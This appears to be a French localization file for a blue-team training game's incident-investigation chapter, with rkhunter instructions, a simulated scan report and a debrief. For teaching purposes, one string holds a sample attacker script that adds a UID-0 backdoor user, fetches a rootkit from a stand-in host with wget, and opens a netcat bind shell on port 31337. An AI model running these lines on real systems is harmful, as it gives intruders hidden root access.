### Histoire « Équipe Bleue », chapitre Investigation : la réponse à incident sur
### une machine attaquée. L'attaquant est fictif ; les journaux, les outils
### et les chemins sont ceux d'un vrai serveur Debian.

chapter-blue-team-investigation = Investigation
    .summary = Lancer rkhunter sur la machine touchée, regarder ses alertes de tes propres yeux, et écrire les notes d'enquête.

## Chapitre 2 : Investigation
blue-team-investigation-welcome-txt = 
  =================================================================================
  ÉQUIPE BLEUE - INVESTIGATION
  =================================================================================
  
  Vous avez détecté des activités suspectes. Maintenant, utilisez rkhunter pour
  investiguer le système.
  
  Votre objectif :
  - Exécuter une analyse complète avec rkhunter
  - Analyser les résultats
  - Identifier les menaces potentielles
  
  Commande : rkhunter --check
  
  =================================================================================

blue-team-scan-results-md = 
  # Résultats de l'analyse rkhunter
  
  ## Résumé
  - Avertissements : 5
  - Suspects : 0
  - OK : 0
  
  ## Résultats détaillés
  
  ### Avertissements
  1. Connexion root SSH autorisée
  2. Processus suspect : /tmp/.malicious_script.sh
  3. Fichier suspect : /tmp/.hacker
  4. Compte utilisateur suspect : hacker
  5. Port suspect ouvert : 31337

blue-team-hacker-file = 
  This file was created by an attacker.
  It contains malicious payloads.
  DO NOT EXECUTE.

blue-team-malicious-script = 
  #!/bin/bash
  # Malicious script installed by attacker
  
  # Create backdoor user
  useradd -ou 0 -g 0 hacker
  
  # Install rootkit
  wget http://malicious.server/rootkit.tar.gz
  tar -xzf rootkit.tar.gz
  
  # Open backdoor port
  nc -lvp 31337 -e /bin/bash

blue-team-investigation-debrief = 
  Excellent travail ! Vous avez identifié plusieurs menaces.
  
  Constats clés :
  - Connexion root par SSH activée
  - Processus malveillant en cours d'exécution
  - Fichiers malveillants présents
  - Compte utilisateur suspect
  - Port porte dérobée ouvert
  
  Suite : endiguez la menace en isolant le système.

blue-team-investigation = Investigation
    .summary = Utilisez rkhunter pour investiguer le système à la recherche de rootkits, de logiciels malveillants et d'autres indicateurs de compromission.

blue-team-investigation-welcome =
  Vous êtes dans la phase d'investigation. Utilisez rkhunter pour réaliser
  un scan complet du système à la recherche d'indicateurs de compromission.

  Étapes :
  1. Lancez rkhunter en root : sudo rkhunter --check
  2. Relisez les résultats du scan
  3. Investiguez les avertissements et les découvertes suspectes
  4. Documentez votre investigation dans scan-results.md

blue-team-investigation-hint-1 = Lancez le scan rkhunter : sudo rkhunter --check

blue-team-investigation-hint-2 = Cherchez des fichiers suspects : ls -la /tmp/

blue-team-investigation-hint-3 = Cherchez des utilisateurs suspects : grep hacker /etc/passwd

blue-team-investigation-step-welcome = Bienvenue dans la phase d'investigation

blue-team-investigation-step-run-scan = Lancer le scan rkhunter

blue-team-investigation-step-analyze-results = Analyser les résultats du scan

blue-team-investigation-step-document = Documenter les résultats de l'investigation

blue-team-investigation-step-end = Investigation terminée

blue-team-investigation-step-welcome-ok = Phase d'investigation commencée.

blue-team-investigation-step-run-scan-ok = Vous avez lancé le scan rkhunter.

blue-team-investigation-step-analyze-results-ok = Vous avez analysé les résultats.

blue-team-investigation-step-document-ok = Vous avez documenté vos découvertes.

blue-team-investigation-step-end-ok = Investigation terminée !

blue-team-investigation-event-run-scan = Le scan rkhunter a tourné (simulé).

blue-team-investigation-event-analyze-results = Vous avez vérifié le système autour des découvertes du scan.

blue-team-investigation-event-document = Les découvertes du scan sont écrites.
